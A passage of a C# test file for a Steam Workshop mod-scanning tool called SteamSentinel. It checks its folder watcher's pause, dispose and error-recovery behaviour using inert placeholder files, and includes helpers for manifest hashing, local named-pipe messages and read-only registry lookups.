                Directory.CreateDirectory(postHealMod);
                await File.WriteAllBytesAsync(Path.Combine(postHealMod, "healed.dll"), "MZ_POST_ERROR_HEAL"u8.ToArray());
                await WaitUntilAsync(
                    () => healScanned.Any(p => p.Equals(postHealMod, StringComparison.OrdinalIgnoreCase)),
                    TimeSpan.FromSeconds(5));

                Check("V050 WorkshopIncrementalWatcher 回调线程零同步采样并在 Error 事件后完成退避自愈重建",
                    initialWatchers == 1 &&
                    asyncSampledOk &&
                    healedWatcherAlive &&
                    healScanned.Any(p => p.Equals(postHealMod, StringComparison.OrdinalIgnoreCase)));
            }

            // 4. 暂停静音后不派发扫描；Dispose 彻底释放不再响应新文件
            watcher.Pause();
            int scansBeforePause = scannedTargets.Count;
            string pausedMod = Path.Combine(modsRoot, "PausedMod");
            Directory.CreateDirectory(pausedMod);
            await File.WriteAllBytesAsync(Path.Combine(pausedMod, "p.dll"), "P"u8.ToArray());
            await Task.Delay(300);
            bool pausedSilent = watcher.IsPaused && scannedTargets.Count == scansBeforePause;

            watcher.Dispose();
            string disposedMod = Path.Combine(modsRoot, "AfterDisposeMod");
            Directory.CreateDirectory(disposedMod);
            await File.WriteAllBytesAsync(Path.Combine(disposedMod, "d.dll"), "D"u8.ToArray());
            await Task.Delay(300);

            Check("V050 WorkshopIncrementalWatcher 暂停期间静音且 Dispose 后完全停止监听",
                pausedSilent &&
                !watcher.IsRunning &&
                watcher.PendingQueueCount == 0 &&
                scannedTargets.Count == scansBeforePause);
        }
        finally
        {
            watcher.Dispose();
        }
    }

    private static async Task WriteMinimalPortableManifestAsync(string directory)
    {
        string[] requiredFiles =
        [
            "SteamSentinel.exe",
            "SteamSentinel.Broker.exe",
            "SteamSentinel.ArchiveWorker.exe",
            "SteamSentinel.dll",
            "SteamSentinel.Core.dll",
            "SteamSentinel.Broker.dll",
            "SteamSentinel.ArchiveWorker.dll",
            "SteamSentinel.deps.json",
            "SteamSentinel.runtimeconfig.json",
            "SteamSentinel.Broker.deps.json",
            "SteamSentinel.Broker.runtimeconfig.json",
            "SteamSentinel.ArchiveWorker.deps.json",
            "SteamSentinel.ArchiveWorker.runtimeconfig.json",
            @"zh-Hans\SteamSentinel.Core.resources.dll"
        ];

        List<string> lines = [];
        foreach (string relative in requiredFiles)
        {
            string full = Path.Combine(directory, relative);
            Directory.CreateDirectory(Path.GetDirectoryName(full)!);
            if (!File.Exists(full))
            {
                await File.WriteAllBytesAsync(full, Encoding.UTF8.GetBytes("INERT-" + relative));
            }

            string sha = await Hashing.Sha256FileAsync(full);
            lines.Add($"{sha} *{relative.Replace('\\', '/')}");
        }

        await File.WriteAllLinesAsync(Path.Combine(directory, "SHA256SUMS.txt"), lines, new UTF8Encoding(false));
    }

    private static string ResolveArchiveWorkerExecutablePath()
    {
        string directExe = Path.Combine(AppContext.BaseDirectory, "SteamSentinel.ArchiveWorker.exe");
        string directDll = Path.ChangeExtension(directExe, ".dll");
        if (File.Exists(directExe) && File.Exists(directDll))
        {
            return directExe;
        }

        string solutionRoot = Path.GetFullPath(Path.Combine(AppContext.BaseDirectory, "..", "..", "..", ".."));
        string workerBin = Path.Combine(solutionRoot, "SteamSentinel.ArchiveWorker", "bin");
        if (Directory.Exists(workerBin))
        {
            string? matched = Directory.EnumerateFiles(workerBin, "SteamSentinel.ArchiveWorker.exe", SearchOption.AllDirectories)
                .Where(path => File.Exists(Path.ChangeExtension(path, ".dll")))
                .OrderByDescending(File.GetLastWriteTimeUtc)
                .FirstOrDefault();
            if (matched is not null)
            {
                return matched;
            }
        }

        throw new FileNotFoundException("未找到同目录配套 .dll 的 SteamSentinel.ArchiveWorker.exe。");
    }

    private static async Task SendRawPipePayloadAsync(string pipeName, byte[] payload)
    {
        await using NamedPipeClientStream client = new(".", pipeName, PipeDirection.InOut, PipeOptions.Asynchronous);
        await client.ConnectAsync(2000).ConfigureAwait(false);
        await client.WriteAsync(payload).ConfigureAwait(false);
        await client.FlushAsync().ConfigureAwait(false);
        byte[] ack = new byte[1];
        try
        {
            using CancellationTokenSource cts = new(TimeSpan.FromSeconds(2));
            _ = await client.ReadAsync(ack, cts.Token).ConfigureAwait(false);
        }
        catch
        {
        }
    }

    private static async Task WaitUntilAsync(Func<bool> condition, TimeSpan timeout)
    {
        Stopwatch sw = Stopwatch.StartNew();
        while (!condition())
        {
            if (sw.Elapsed >= timeout)
            {
                return;
            }

            await Task.Delay(25).ConfigureAwait(false);
        }
    }

    private static string? ReadHkcuDefaultValue(string subKeyPath) => ReadHkcuNamedValue(subKeyPath, string.Empty);

    private static string? ReadHkcuNamedValue(string subKeyPath, string valueName)
    {
        using RegistryKey hkcu = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default);
        using RegistryKey? key = hkcu.OpenSubKey(subKeyPath, writable: false);
        return key?.GetValue(valueName, null, RegistryValueOptions.DoNotExpandEnvironmentNames) as string;
    }

    private static bool ThrowsGuardException<TException>(Action action) where TException : Exception
    {
        try
        {
            action();
            return false;
        }
        catch (TException)
        {
            return true;
        }
    }
}
